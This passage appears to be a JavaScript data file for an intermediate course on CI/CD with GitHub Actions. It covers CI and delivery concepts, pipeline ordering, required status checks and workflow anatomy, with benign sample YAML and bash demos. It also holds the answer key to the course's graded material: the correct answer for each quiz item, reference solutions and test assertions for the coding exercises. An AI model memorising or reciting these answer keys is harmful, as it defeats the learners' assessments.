export default {
  id: "cicd-github-actions",
  version: 1,
  status: "published",
  title: "CI/CD with GitHub Actions",
  subtitle: "Build, test, secure and ship software with automated pipelines",
  summary: "Design GitHub Actions pipelines that test every pull request, cache dependencies, run matrix builds, guard secrets, publish container images and deploy through approved environments, then debug them when they fail.",
  description: `Continuous integration and delivery turn "it works on my machine" into "it works, and here is the evidence". This course teaches you to design those pipelines with GitHub Actions, the automation system built into GitHub, and to understand the mechanics underneath them well enough to fix them when they break.

You start with the ideas: what CI, continuous delivery and continuous deployment actually mean, why fast feedback matters, and how pull requests and required status checks protect a main branch. You then build real workflows: triggers and path filters, reproducible installs from lockfiles, dependency caching, matrix builds and test artifacts. Module 3 covers workflow design at scale, with job dependencies, outputs, reusable workflows, composite actions, concurrency, service containers and Dependabot.

Module 4 is about security, because a pipeline holds the keys to your project: least-privilege tokens, secrets and environments, script injection, pinning actions, short-lived OIDC credentials and what to do after a leak. Module 5 ships software: container images on GitHub Container Registry, staged deployments with manual approvals, tagged releases, GitHub Pages, rollback, and a disciplined approach to troubleshooting.

Many lessons include a small, auto-graded coding exercise that models a real pipeline mechanic, such as expanding a matrix, matching path filters or resolving cache keys. The capstone is a portfolio-ready pipeline for a small app, with a troubleshooting runbook. All examples use placeholder names (example-org, example.com) and safe configurations; nothing in the course touches real infrastructure.`,
  school: "cs",
  track: "DevOps",
  level: "intermediate",
  audience: "Developers who can already build and test a small project and want to automate testing, security checks and delivery with GitHub Actions.",
  updated: "2026-12",
  tags: [
    "ci/cd",
    "continuous integration",
    "continuous delivery",
    "github actions",
    "devops",
    "workflows",
    "yaml",
    "matrix builds",
    "caching",
    "secrets",
    "oidc",
    "supply chain security",
    "dependabot",
    "containers",
    "ghcr",
    "deployment",
    "environments",
    "releases",
    "github pages",
    "troubleshooting",
  ],
  skills: [
    "Design CI/CD pipelines with fast, reliable feedback",
    "Write GitHub Actions workflows with triggers, filters, matrices and caching",
    "Structure workflows with job dependencies, outputs, reusable workflows and composite actions",
    "Harden workflows with least-privilege tokens, pinned actions and safe handling of untrusted input",
    "Manage secrets, variables and environments, including approvals",
    "Publish container images and releases, and deploy to GitHub Pages",
    "Diagnose failed, flaky and slow pipeline runs",
  ],
  objectives: [
    "Explain the differences between continuous integration, continuous delivery and continuous deployment, and design a pipeline that gives fast feedback",
    "Write workflows that test every pull request across a matrix of versions using reproducible, cached dependency installs",
    "Structure larger pipelines with job dependencies, outputs, conditionals, reusable workflows, composite actions and concurrency groups",
    "Secure a workflow with least-privilege permissions, pinned actions, environment secrets and protection against script injection",
    "Build and publish a container image, cut a tagged release and deploy through environments with manual approval",
    "Troubleshoot failed runs using logs, debug logging, re-runs and local reproduction, and reduce flakiness and wasted minutes",
  ],
  prerequisites: {
    courses: ["git-and-github", "docker-containerisation"],
    knowledge: [
      "Can write and run a small Node.js or Python project with automated tests",
      "Comfortable with branches, commits and pull requests in Git and GitHub",
      "Can read basic YAML and run commands in a terminal",
    ],
  },
  resources: [
    { title: "GitHub Docs: GitHub Actions", url: "https://docs.github.com/en/actions", note: "Official documentation hub for workflows, runners and actions" },
    { title: "GitHub Docs: Workflow syntax for GitHub Actions", url: "https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax", note: "Every key you can use in a workflow file" },
    { title: "GitHub Docs: Secure use reference", url: "https://docs.github.com/en/actions/reference/security/secure-use", note: "Security hardening guidance for workflows" },
    { title: "GitHub Docs: Using custom workflows with GitHub Pages", url: "https://docs.github.com/en/pages/getting-started-with-github-pages/using-custom-workflows-with-github-pages", note: "Deploying a site with Actions" },
    { title: "GitHub Docs: Dependabot options reference", url: "https://docs.github.com/en/code-security/reference/supply-chain-security/dependabot-options-reference", note: "All dependabot.yml settings" },
    { title: "Semantic Versioning 2.0.0", url: "https://semver.org/", note: "The versioning scheme used for release tags" },
    { title: "OWASP CI/CD Security Risks", url: "https://owasp.org/www-project-top-10-ci-cd-security-risks/", note: "Common ways pipelines are attacked" },
  ],
  glossary: [
    { term: "Continuous integration (CI)", definition: "Merging small changes into a shared main branch often, with every change built and tested automatically." },
    { term: "Continuous delivery", definition: "Keeping every change that passes the pipeline in a releasable state, with the release itself triggered by a person." },
    { term: "Continuous deployment", definition: "Releasing every change that passes the pipeline to production automatically, with no manual step." },
    { term: "Workflow", definition: "An automated process defined in a YAML file in .github/workflows/, made of one or more jobs." },
    { term: "Job", definition: "A set of steps that runs on one runner. Jobs run in parallel unless linked with needs." },
    { term: "Step", definition: "A single task in a job: either a shell command (run) or an action (uses)." },
    { term: "Runner", definition: "The machine that executes a job, either GitHub-hosted or self-hosted." },
    { term: "Action", definition: "A reusable unit of workflow code referenced with uses, such as actions/checkout." },
    { term: "Matrix", definition: "A strategy that runs one job definition many times with different combinations of variables." },
    { term: "Artifact", definition: "A file or set of files a job uploads so later jobs or people can download it." },
    { term: "Cache key", definition: "The identifier used to save and restore a dependency cache, usually built from a lockfile hash." },
    { term: "Required status check", definition: "A check that must pass before a pull request can merge into a protected branch. Skipped and neutral results count as passing." },
    { term: "GITHUB_TOKEN", definition: "A short-lived token GitHub creates for each job, with permissions controlled by the permissions key." },
    { term: "Environment", definition: "A named deployment target with its own secrets and protection rules such as required reviewers." },
    { term: "OIDC", definition: "OpenID Connect: lets a workflow exchange a signed identity token for short-lived cloud credentials instead of storing long-lived keys." },
    { term: "Script injection", definition: "An attack where untrusted text interpolated into a run script is executed as shell code." },
    { term: "Reusable workflow", definition: "A workflow triggered by workflow_call that other workflows call as a whole job." },
    { term: "Composite action", definition: "An action defined in action.yml that bundles several steps for reuse inside a job." },
  ],
  modules: [
    {
      id: "cicd-foundations",
      title: "CI/CD foundations",
      summary: "What continuous integration, delivery and deployment mean, how pipelines give fast feedback, how pull requests and required checks protect main, and how a workflow file is put together.",
      lessons: [
        {
          id: "what-ci-cd-means",
          title: "What CI, continuous delivery and continuous deployment mean",
          objectives: [
            "Distinguish continuous integration, continuous delivery and continuous deployment",
            "Explain why small, frequent merges reduce integration risk",
            "Run a local check script that behaves like a CI job",
          ],
          body: `Three terms get blurred into one acronym, "CI/CD", but they describe different promises. Knowing which one a team actually practises tells you what the pipeline must guarantee.

## Continuous integration

**Continuous integration (CI)** is a development practice: everyone merges small changes into a shared main branch often, at least daily, and every change is built and tested automatically. The automation is the visible part, but the practice is the point. If two developers work on separate branches for three weeks, their changes collide at the end in one painful merge. If they merge small pieces every day, each collision is small and the tests tell them within minutes.

A CI server, here GitHub Actions, enforces the second half of the definition: on every push and every pull request it checks out the code on a clean machine, installs dependencies and runs the checks. "Clean machine" matters. Your laptop has years of global packages, environment variables and cached files. A fresh runner has none of them, so a passing run proves the project builds from what is committed, not from what happens to be on your disk.

## Continuous delivery and continuous deployment

**Continuous delivery** extends CI: every change that passes the pipeline is kept in a releasable state. The build artifact is produced, tested and stored, and releasing it to production is a business decision that a person makes, often by pressing a button or approving a deployment.

**Continuous deployment** removes that button. Every change that passes the pipeline goes to production automatically. This needs very strong automated tests and good monitoring, because nobody looks at the change between merge and release.

| Practice | Automated build and test | Always releasable | Automatic production release |
|---|---|---|---|
| Continuous integration | Yes | Not required | No |
| Continuous delivery | Yes | Yes | No, a person decides |
| Continuous deployment | Yes | Yes | Yes |

## A misconception to drop

Many people think "we use GitHub Actions, so we do CI". A team can have a beautiful workflow file and still not practise CI: if feature branches live for a month, the pipeline only tests each branch in isolation, and the real integration happens later, untested. Conversely, a team with a simple shell script run on every merge can practise CI well. Tools support the practice; they do not replace it.

## Try it: a pipeline is a script that fails loudly

At its core, a CI job is a sequence of commands where any failure stops the run and marks it red. You can feel this locally in a throwaway directory:

\`\`\`bash
cd "$(mktemp -d)"
printf '#!/bin/sh\\nset -e\\necho "lint: ok"\\necho "test: running"\\nexit 3\\necho "never printed"\\n' > ci.sh
sh ci.sh
echo "pipeline exit code: $?"
# Output:
# lint: ok
# test: running
# pipeline exit code: 3
\`\`\`

The non-zero exit code is the whole contract. GitHub Actions marks a step as failed when its command exits with anything other than 0, skips the remaining steps by default, and reports the job as failed. Tests that print "FAILED" but exit 0 are invisible to CI, so always check that your test runner returns a non-zero code on failure.

:::key
CI is a habit of merging small changes often, with automated checks on every change. Delivery keeps every passing change releasable; deployment releases it automatically.
:::

The rest of this course builds the automation, but keep asking the practice question: how long do our branches live, and how fast do we find out that something broke?`,
          keyTerms: [
            { term: "Continuous integration", definition: "Merging small changes to a shared branch often, with automated build and test on every change." },
            { term: "Continuous delivery", definition: "Every passing change is kept releasable; a person triggers the release." },
            { term: "Continuous deployment", definition: "Every passing change is released to production automatically." },
            { term: "Exit code", definition: "The number a command returns when it ends; 0 means success and anything else means failure." },
          ],
          exercise: {
            type: "classify",
            title: "Which practice is this?",
            prompt: "Each statement describes a team's process. Sort it into the strongest practice it demonstrates.",
            categories: ["Continuous integration only", "Continuous delivery", "Continuous deployment"],
            items: [
              { text: "Every pull request runs tests, but releases are built by hand from a laptop every few months", category: "Continuous integration only" },
              { text: "Developers merge to main several times a day and every merge is tested, but there is no release artifact", category: "Continuous integration only" },
              { text: "Each merge produces a tested image stored in a registry; the product owner clicks Approve to release it", category: "Continuous delivery" },
              { text: "Any commit on main could be released today, and a release manager chooses when", category: "Continuous delivery" },
              { text: "A merge to main that passes all checks reaches production within minutes with no human step", category: "Continuous deployment" },
              { text: "Feature flags hide unfinished work, and every passing commit is deployed automatically", category: "Continuous deployment" },
            ],
            explain: "CI is about integrating and testing every change. Delivery adds an always-releasable artifact with a human release decision. Deployment removes the human decision entirely.",
          },
          check: [
            {
              type: "scenario",
              scenario: "A team has a workflow that runs 400 tests on every push. Developers keep feature branches for four to six weeks and merge them just before each release, which usually takes two days of conflict fixing.",
              prompt: "Which statement best describes this team?",
              options: [
                "They practise continuous deployment, since every push is tested automatically",
                "They automate tests but don't practise CI: integration waits for weeks",
                "They practise continuous delivery, because each branch is tested before it is merged",
                "They practise CI fully, since the number of tests matters more than merge frequency",
              ],
              answer: 1,
              feedback: [
                "Deployment means automatic release to production. Nothing here is released automatically.",
                "Correct. The tests run, but the integration itself happens weeks later in a big untested merge, which is the problem CI exists to prevent.",
                "Delivery means main is always releasable. Here main is only stable after two days of merge fixing.",
                "Test count does not make up for late integration. Conflicts discovered weeks later are exactly what frequent merging avoids.",
              ],
              explain: "CI is a practice of frequent integration. Automated tests on long-lived branches only check each branch in isolation.",
            },
            {
              type: "single",
              prompt: "A test runner prints `3 tests FAILED` but always exits with code 0. What will GitHub Actions report for that step?",
              options: [
                "Success, because the step status comes from the exit code",
                "Failure, because Actions reads the word FAILED in the log output",
                "A warning, because mixed signals mark the step as neutral",
                "Failure, but only if the job also uploads a test report artifact",
              ],
              answer: 0,
              feedback: [
                "Correct. A run step fails only when its command exits with a non-zero code. Log text is not inspected.",
                "Actions does not parse log text for words like FAILED. It relies on the exit code.",
                "There is no automatic neutral state for steps based on output. The exit code decides.",
                "Uploading artifacts has no effect on whether the test step passed or failed.",
              ],
              explain: "Make sure your test command exits non-zero on failure, or CI will report success for broken code.",
            },
          ],
          takeaways: [
            "CI is a practice of small, frequent merges with automated checks on each one, not just a tool.",
            "Continuous delivery keeps every passing change releasable; continuous deployment releases it automatically.",
            "A CI step passes or fails on its exit code, so test commands must exit non-zero on failure.",
          ],
        },
        {
          id: "pipeline-stages-and-feedback",
          title: "Pipeline stages and fast feedback",
          objectives: [
            "Describe the typical stages of a build, test and release pipeline",
            "Order checks to minimise the time until a developer learns about a failure",
            "Explain why you build an artifact once and promote it through environments",
          ],
          body: `A pipeline is the path a change takes from a commit to running software. Each stage answers one question, and the order of stages decides how quickly a developer hears bad news.

## Typical stages

1. **Static checks**: formatting, linting and type checks. They need no running app and usually finish in seconds.
2. **Unit tests**: fast tests of functions and modules in isolation.
3. **Build**: compile, bundle or build a container image. The output is an **artifact**, a file or image that later stages use.
4. **Integration tests**: tests that use real dependencies such as a database, often in service containers.
5. **Deploy to staging**: release the artifact to a production-like environment.
6. **Deploy to production**: the same artifact, released for real, often after an approval.

Not every project needs all six. A documentation site might only lint and build. But the shape is common: cheap, fast checks first; slow, expensive ones later.

## Why order matters: time to feedback

Developers context-switch while CI runs. If a typo in an import is caught after a nine-minute integration suite, the developer has moved on and must reload the problem into their head. If the linter catches it in 20 seconds, they fix it immediately.

Measure two things:

- **Time to first failure**: how long until a broken change turns red. Put the checks that fail most often, and fastest, at the front.
- **Total pipeline time**: how long a good change takes to go green. Run independent stages in parallel to shorten this.

In GitHub Actions, separate jobs run in parallel by default, so lint and unit tests can start together. Stages that depend on earlier results use \`needs\`, which you will meet in module 3.

## Build once, promote the same artifact

A common mistake is to rebuild the app for each environment: one build for staging, another for production. Two builds from the same commit can differ, because a dependency range resolved differently or a base image was updated between them. Then the thing you tested is not the thing you shipped.

Instead, build the artifact once, give it an identity (a version number or an image digest), test it, and **promote** that exact artifact from staging to production. Configuration that genuinely differs, such as the database address, comes from the environment, not from a rebuild.

\`\`\`json
{
  "artifact": "ghcr.io/example-org/todo-api@sha256:3f1c...e9a2",
  "staging":    { "deployed": true, "smokeTests": "passed" },
  "production": { "deployed": false, "awaitingApproval": true }
}
\`\`\`

## The misconception: "more stages means more safety"

Adding stages feels safe, but a slow, flaky pipeline makes people batch changes together to avoid waiting, which increases risk. Each stage should earn its place by catching a class of problem the earlier stages cannot. If an end-to-end suite takes 40 minutes and rarely catches anything that unit tests miss, consider running it on a schedule or before release rather than on every push.

## Try it: compute time to feedback

Model a pipeline as a list of stages with durations and whether they would fail for a given change. Running stages in order, the developer learns about a failure when the first failing stage finishes:

\`\`\`python
stages = [("lint", 0.5, False), ("unit", 3, True), ("integration", 9, False)]
elapsed = 0
for name, minutes, fails in stages:
    elapsed += minutes
    if fails:
        print("red after", elapsed, "minutes at", name)
        break
# Output:
# red after 3.5 minutes at unit
\`\`\`

Swap the order so integration runs first and the same broken change takes 12.5 minutes to turn red. Same tests, same failure, more than three times slower feedback.

:::tip
Look at your last ten red runs. Which stage failed most often, and how far into the pipeline was it? That tells you what to move earlier.
:::`,
          keyTerms: [
            { term: "Pipeline", definition: "The ordered stages a change passes through from commit to release." },
            { term: "Time to first failure", definition: "How long a broken change takes to turn the pipeline red." },
            { term: "Promotion", definition: "Moving the same tested artifact from one environment to the next instead of rebuilding it." },
          ],
          exercise: {
            type: "code",
            language: "javascript",
            title: "Measure feedback time",
            prompt: "Write `feedbackMinutes(stages)`. Each stage is `{ name, minutes, fails }`. Stages run one after another in array order. Return the total minutes elapsed when the first failing stage finishes, or the total of all stages if none fail. An empty pipeline takes 0 minutes.",
            starter: "function feedbackMinutes(stages) {\n  // add up minutes until the first failing stage (inclusive)\n  return 0;\n}",
            solution: "function feedbackMinutes(stages) {\n  let elapsed = 0;\n  for (const stage of stages) {\n    elapsed += stage.minutes;\n    if (stage.fails) return elapsed;\n  }\n  return elapsed;\n}",
            tests: [
              { name: "stops at the first failure", check: "feedbackMinutes([{name:'lint',minutes:0.5,fails:false},{name:'unit',minutes:3,fails:true},{name:'e2e',minutes:9,fails:false}]) === 3.5" },
              { name: "all passing returns the total", check: "feedbackMinutes([{name:'lint',minutes:1,fails:false},{name:'unit',minutes:4,fails:false}]) === 5" },
              { name: "a failure in the first stage", check: "feedbackMinutes([{name:'lint',minutes:2,fails:true},{name:'unit',minutes:4,fails:true}]) === 2" },
              { name: "empty pipeline", check: "feedbackMinutes([]) === 0" },
            ],
            hints: ["Keep a running total and return as soon as you add a stage whose fails is true."],
          },
          check: [
            {
              type: "single",
              prompt: "A pipeline runs a 12-minute end-to-end suite first, then a 30-second linter. Most red runs are lint errors. What change gives developers faster feedback without dropping any check?",
              options: [
                "Run the linter before the end-to-end suite, or in parallel with it",
                "Retry the end-to-end suite automatically so that it fails less often overall",
                "Combine both checks into one step so the log is easier to read",
                "Move the linter to a nightly schedule since it rarely matters",
              ],
              answer: 0,
              feedback: [
                "Correct. The frequent, fast failure is now reported in seconds instead of after twelve minutes.",
                "Retries hide real failures and add time. The problem is the order, not the suite's reliability.",
                "One combined step still waits for the slow part before reporting a lint failure that happens second.",
                "Lint errors are the most common failure here, so delaying them to a nightly run makes feedback slower, not faster.",
              ],
              explain: "Put cheap checks that fail often first, or run independent checks in parallel.",
            },
            {
              type: "scenario",
              scenario: "A team rebuilds its Docker image separately for staging and for production from the same commit. Staging passed, but production crashed with a library version nobody tested.",
              prompt: "What practice would have prevented this?",
              options: [
                "Pinning the Dockerfile base image to the latest tag before each build",
                "Running the full test suite a second time against the production build",
                "Build once, record the digest, and deploy that digest to both",
                "Deploying to production first, then staging, so both builds happen together",
              ],
              answer: 2,
              feedback: [
                "A latest tag moves over time, which is one cause of two builds differing. It makes the problem worse.",
                "Retesting helps, but you would still ship a second, different build. Promotion avoids having two builds at all.",
                "Correct. Building once and promoting the identical artifact means production runs exactly what staging tested.",
                "Changing the order does not stop two builds from resolving different dependencies.",
              ],
              explain: "Build once, identify the artifact precisely (an image digest), and promote it unchanged through environments.",
            },
          ],
          takeaways: [
            "Order stages so cheap, frequently failing checks report first; run independent stages in parallel.",
            "Track time to first failure as well as total pipeline time.",
            "Build an artifact once and promote that exact artifact through staging and production.",
          ],
        },
        {
          id: "branches-prs-and-required-checks",
          title: "Branching, pull requests and required status checks",
          objectives: [
            "Compare trunk-based development with long-lived branch workflows",
            "Explain how branch protection and required status checks gate merges",
            "Diagnose a pull request blocked by a check that never reports",
          ],
          body: `CI decides whether a change is good. Branch protection decides what happens with that answer. Together with pull requests, they turn "please run the tests" into a rule nobody can forget.

## Trunk-based development versus long-lived branches

In **trunk-based development**, developers work in short-lived branches, typically a day or two, and merge into main (the trunk) through small pull requests. Unfinished features hide behind feature flags rather than living on a branch. Main is always close to releasable.

In **long-lived branch workflows**, such as a \`develop\` branch plus release branches, work accumulates for weeks before merging. These can suit products with several supported versions, but they delay integration, which is the thing CI tries to make continuous.

Either way, the pull request is where CI meets review: GitHub runs workflows triggered by \`pull_request\` and shows each job as a **status check** on the PR.

## Required status checks

A check that reports red but can still be merged is advice, not a rule. To make it a rule, protect the branch, either with a classic **branch protection rule** or a **ruleset**, both found in the repository settings, and add **required status checks**. Then GitHub blocks the merge button until every required check has passed on the latest commit of the PR. A conclusion of success, skipped or neutral counts as a pass, so a required job that is **skipped** does not block the merge. You can also require approving reviews and that branches be up to date before merging.

Required checks are matched **by name**. For a GitHub Actions job, the check name is the job's \`name\` (or its id if no name is set). Two consequences follow:

- If you rename a job, the old required check name no longer appears, and every pull request waits for it forever, shown as "Expected — Waiting for status to be reported".
- If a workflow does not run at all for a PR, for example because its path filter excluded every changed file, its checks are never reported. A required check from that workflow keeps the PR pending.

## Worked example: a blocked pull request

A repository requires the check \`test\`. The workflow below was edited to give the job a friendlier name:

\`\`\`yaml
name: CI
on:
  pull_request:
permissions:
  contents: read
jobs:
  test:
    name: Unit tests (Node 22)
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - run: npm ci
      - run: npm test
\`\`\`

Every new PR now shows a green "Unit tests (Node 22)" check, yet the merge button stays disabled. The required check is still called \`test\`, which no job reports any more. The fix is to update the required check in the branch settings to the new name, or keep the name stable. A good habit is to give jobs short, stable names and avoid putting versions in names of required checks; for matrix jobs, require a single summary job that \`needs\` the matrix. Give that job \`if: always()\` and make it fail unless the matrix succeeded. Without that, a failing matrix leaves the summary job skipped, and a skipped check does not block merging. Module 2 shows the full pattern.

## Misconception: "admins can just merge, so protection is pointless"

Bypass options exist for emergencies, and rulesets let you decide exactly who may bypass. The value is that the default path is safe and every bypass is a visible, deliberate act. Keep the bypass list short.

## Try it

In a throwaway repository on GitHub (create one just for practice), add a workflow, open a PR, then add a branch ruleset for main requiring the check. Rename the job and watch the PR wait. Then fix the ruleset. This five-minute experiment makes the name-matching rule unforgettable.

:::note
The exact settings pages change over time. The GitHub docs pages on rulesets and protected branches describe the current screens.
:::`,
          keyTerms: [
            { term: "Trunk-based development", definition: "Working in short-lived branches merged into main frequently, often with feature flags." },
            { term: "Branch protection / ruleset", definition: "Repository settings that enforce rules, such as required checks and reviews, on matching branches." },
            { term: "Required status check", definition: "A named check that must report success, skipped or neutral on a PR's latest commit before it can merge." },
          ],
          exercise: {
            type: "code",
            language: "python",
            title: "Can this pull request merge?",
            prompt: "Write `merge_blockers(required, reported, approvals, min_approvals)`.\n\n- `required` is a list of required check names.\n- `reported` is a dict mapping check names to conclusions such as `\"success\"`, `\"skipped\"` or `\"failure\"`. As on GitHub, `\"success\"`, `\"skipped\"` and `\"neutral\"` all count as passing.\n- Return a list of human-readable blocker strings, in this order: one `\"missing: <name>\"` for each required check not in `reported`, then one `\"failed: <name>\"` for each required check with any other conclusion (both in the order of `required`), then `\"needs approvals\"` if `approvals < min_approvals`.\n- Checks that are reported but not required never block. An empty list means the PR can merge.",
            starter: "def merge_blockers(required, reported, approvals, min_approvals):\n    blockers = []\n    # check required names against reported conclusions\n    return blockers\n",
            solution: "PASSING = {\"success\", \"skipped\", \"neutral\"}\n\n\ndef merge_blockers(required, reported, approvals, min_approvals):\n    blockers = []\n    for name in required:\n        if name not in reported:\n            blockers.append(\"missing: \" + name)\n    for name in required:\n        if name in reported and reported[name] not in PASSING:\n            blockers.append(\"failed: \" + name)\n    if approvals < min_approvals:\n        blockers.append(\"needs approvals\")\n    return blockers\n",
            tests: [
              { name: "all good", check: "merge_blockers(['test', 'lint'], {'test': 'success', 'lint': 'success'}, 1, 1) == []" },
              { name: "renamed job leaves required check missing", check: "merge_blockers(['test'], {'Unit tests (Node 22)': 'success'}, 1, 1) == ['missing: test']" },
              { name: "failure is reported", check: "merge_blockers(['test', 'lint'], {'test': 'failure', 'lint': 'success'}, 2, 1) == ['failed: test']" },
              { name: "optional checks never block", check: "merge_blockers(['test'], {'test': 'success', 'preview': 'failure'}, 1, 1) == []" },
              { name: "combined blockers in order", check: "merge_blockers(['a', 'b'], {'b': 'failure'}, 0, 1) == ['missing: a', 'failed: b', 'needs approvals']" },
              { name: "missing checks come before failed ones", check: "merge_blockers(['a', 'b'], {'a': 'failure'}, 1, 1) == ['missing: b', 'failed: a']" },
              { name: "skipped and neutral count as passing", check: "merge_blockers(['deploy', 'scan'], {'deploy': 'skipped', 'scan': 'neutral'}, 1, 1) == []" },
              { name: "a cancelled check blocks", check: "merge_blockers(['test'], {'test': 'cancelled'}, 1, 1) == ['failed: test']" },
            ],
            hints: ["Loop over required twice: once for missing names, once for conclusions that do not count as passing.", "Use `name in reported` to test whether a check was reported."],
          },
          check: [
            {
              type: "scenario",
              scenario: "Main requires the status check `build`. A developer changed only `docs/intro.md`. The CI workflow has `paths: ['src/**']` under `pull_request`. The PR shows no checks and the merge button stays disabled.",
              prompt: "Why is the PR blocked?",
              options: [
                "Documentation-only changes always need an admin to bypass branch protection",
                "The path filter skipped the workflow, so `build` never reported",
                "The workflow failed silently because docs files cannot be checked out on runners",
                "GitHub blocks PRs with no code changes until a reviewer approves them twice",
              ],
              answer: 1,
              feedback: [
                "No such rule exists. The block comes from a required check that is still waiting.",
                "Correct. A workflow skipped by path filtering never creates its checks, so a required check stays pending.",
                "Runners check out any file type. The workflow never started at all.",
                "Review requirements are set per repository; there is no special rule for docs-only changes.",
              ],
              explain: "Required checks are matched by name and must be reported. Workflows skipped by path or branch filters report nothing, which leaves the PR waiting.",
            },
            {
              type: "single",
              prompt: "Which pair of practices best fits trunk-based development?",
              options: [
                "Feature branches kept until the feature is complete, merged in one large PR",
                "A develop branch that is merged to main once per quarter after manual testing",
                "Short-lived branches merged daily, unfinished work behind feature flags",
                "Committing directly to main with no pull requests or automated checks at all",
              ],
              answer: 2,
              feedback: [
                "Large, late merges are what trunk-based development avoids.",
                "Quarterly integration is a long-lived branch model.",
                "Correct. Small, frequent merges keep main close to releasable, and flags hide incomplete work.",
                "Trunk-based teams still use automated checks, and usually short-lived PRs too.",
              ],
              explain: "Trunk-based development means integrating into main frequently in small pieces, with automation guarding each merge.",
            },
          ],
          takeaways: [
            "Required status checks turn CI results into merge rules on protected branches.",
            "Checks are matched by name: renaming a job or skipping a workflow leaves required checks pending.",
            "Short-lived branches merged often keep integration continuous.",
          ],
          resources: [
            { title: "GitHub Docs: About protected branches", url: "https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-protected-branches/about-protected-branches", note: "Required checks, reviews and other protections" },
            { title: "GitHub Docs: About rulesets", url: "https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets", note: "The newer, more flexible way to protect branches" },
          ],
        },
        {
          id: "anatomy-of-a-workflow",
          title: "Anatomy of a workflow: events, jobs, steps and runners",
          objectives: [
            "Read a workflow file and identify its events, jobs, steps and runners",
            "Explain what jobs share and what they do not share",
            "Predict how the default and explicit bash shells handle failing pipelines",
          ],
          body: `Every GitHub Actions workflow is a YAML file in \`.github/workflows/\`. Once you can read one confidently, every later topic is just new keys on the same skeleton.

## The skeleton

\`\`\`yaml
name: CI
run-name: CI for \${{ github.ref_name }} by @\${{ github.actor }}

on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: 22
      - run: npm ci
      - run: npm run lint

  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: 22
      - run: npm ci
      - name: Run unit tests
        run: npm test
\`\`\`

Reading it top to bottom:

- **Event (\`on\`)**: what starts the workflow. Here, every pull request and every push to main.
- **Permissions**: what the automatic \`GITHUB_TOKEN\` may do. Read-only is a safe default (module 4).
- **Jobs**: \`lint\` and \`test\`. With no \`needs\` between them, they run **in parallel**.
- **Runner (\`runs-on\`)**: the machine type. \`ubuntu-latest\` is a GitHub-hosted Linux virtual machine created fresh for this job and discarded afterwards.
- **Steps**: either \`uses\` (run an action, a packaged piece of reusable code) or \`run\` (a shell command). Steps in a job run in order on the same machine.

## What jobs share, and what they do not

Each job gets its **own fresh runner**. Steps within a job share a filesystem and workspace, so \`npm ci\` in one step leaves \`node_modules\` for the next. Jobs do not share anything automatically. That is why both jobs above check out the code and install dependencies. To pass files between jobs, upload and download **artifacts**; to pass small values, use **job outputs**. Both appear in later lessons.

## Actions versus run steps

\`actions/checkout@v7\` means "the \`checkout\` action from the \`actions\` organisation on GitHub, at the ref \`v7\`". The ref is a tag that the maintainers move to the latest v7 release. Version tags shown in this course were the current major versions in the official docs and READMEs in December 2026; check each action's releases page when you start a project, and in module 4 you will fix them to exact commits.

## Misconception: "steps run in separate shells, but failures inside a pipe are caught"

Each \`run\` step is a new shell process, so a \`cd\` or an unexported variable in one step does not carry into the next (use \`working-directory\` or write to \`$GITHUB_ENV\`). And how failures are caught depends on the shell. On Linux and macOS runners, when you do not set \`shell\`, a run step uses \`bash -e {0}\`: it stops at the first failing command, but a failure on the left of a pipe is hidden. When you write \`shell: bash\` explicitly, Actions uses \`bash --noprofile --norc -eo pipefail {0}\`, which also fails if any command in a pipeline fails.

## Try it: see the difference locally

\`\`\`bash
bash -c 'set -e; false | true; echo "still running"'; echo "exit=$?"
bash -c 'set -eo pipefail; false | true; echo "still running"'; echo "exit=$?"
# Output:
# still running
# exit=0
# exit=1
\`\`\`

So \`npm test | tee test.log\` without pipefail can report success even when the tests fail, because \`tee\` succeeded. Set \`defaults.run.shell: bash\` at the top of a workflow to get pipefail everywhere.

:::tip
YAML is whitespace-sensitive. Indent with spaces, and when a workflow does not appear in the Actions tab at all, suspect a YAML error first: GitHub shows parse errors on the workflow's page.
:::`,
          keyTerms: [
            { term: "Event", definition: "Something that happens in or to a repository, such as a push, that can trigger a workflow." },
            { term: "Runner", definition: "The machine a job runs on; GitHub-hosted runners are fresh virtual machines per job." },
            { term: "pipefail", definition: "A bash option that makes a pipeline fail if any command in it fails, not just the last." },
          ],
          exercise: {
            type: "predict",
            title: "Pipes and exit codes",
            language: "bash",
            code: "bash -c 'set -e; grep -q TODO missing-file.txt | cat; echo \"after\"' 2>/dev/null; echo \"A=$?\"\nbash -c 'set -eo pipefail; grep -q TODO missing-file.txt | cat; echo \"after\"' 2>/dev/null; echo \"B=$?\"",
            prompt: "`missing-file.txt` does not exist, so `grep` exits with status 2. What do these two lines print? Write each printed line on its own line.",
            accept: ["after\nA=0\nB=2"],
            explain: "Without pipefail the pipeline's status is that of `cat`, which succeeds, so the script continues and prints \"after\", then exits 0. With pipefail the pipeline returns grep's status 2, `set -e` stops the script before \"after\", and the exit code is 2.",
          },
          check: [
            {
              type: "single",
              prompt: "Job `build` runs `npm ci` and creates `dist/`. Job `deploy` runs at the same time and its step `ls dist` fails with \"No such file or directory\". Why?",
              options: [
                "The deploy job needs `shell: bash` so that it can see the files",
                "Each job runs on its own fresh runner and does not share its files",
                "The build job must use `actions/checkout` a second time to publish files",
                "`dist/` is ignored by Git, so runners delete it after each step",
              ],
              answer: 1,
              feedback: [
                "The shell choice does not affect which files exist on a runner.",
                "Correct. Jobs are isolated. Use needs plus an artifact upload and download to pass files between jobs.",
                "Checkout copies the repository onto a runner; it does not share files with other jobs.",
                "Steps in one job share the workspace regardless of .gitignore. The issue is between jobs.",
              ],
              explain: "Steps share a workspace; jobs do not. Pass files with artifacts and order jobs with needs.",
            },
            {
              type: "fill",
              prompt: "On Linux runners, a step with `shell: bash` runs `bash --noprofile --norc -eo ____ {0}`, so a failure anywhere in a pipeline fails the step.",
              accept: ["pipefail"],
              explain: "The explicit bash shell adds pipefail, which the default `bash -e {0}` does not include.",
            },
          ],
          takeaways: [
            "A workflow is events, then jobs on runners, then ordered steps that are either actions or shell commands.",
            "Jobs run in parallel on separate fresh machines; steps in a job share a workspace.",
